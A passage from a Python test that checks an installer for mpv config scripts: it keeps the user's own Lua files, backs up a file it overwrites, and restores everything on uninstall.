    (their own scripts stopped loading). Removed, only what it added goes, and what it set aside comes back."""
    home = tmp_path / "home"
    scripts = home / ".config/mpv/scripts"
    (scripts / "lib").mkdir(parents=True)
    (scripts / "mine.lua").write_text("-- the user's own\n")
    (scripts / "burst.lua").write_text("-- the user's own burst\n")
    d, meta = _quarantined(tmp_path, "D1", "~/.config/mpv", {"scripts/burst.lua": "-- v1\n", "scripts/burst/helper.lua": "-- h\n"})
    out = delivery.install(d, meta, tmp_path / "apps", home=home)
    assert (scripts / "mine.lua").read_text() == "-- the user's own\n" and (scripts / "lib").is_dir()
    assert (scripts / "burst.lua").read_text() == "-- v1\n" and (scripts / "burst.lua.before-D1").exists()
    assert sorted(out["installed_files"]) == [str(scripts / "burst.lua"), str(scripts / "burst/helper.lua")]
    delivery.uninstall(out)
    assert sorted(p.name for p in scripts.iterdir()) == ["burst.lua", "lib", "mine.lua"]
    assert (scripts / "burst.lua").read_text() == "-- the user's own burst\n"
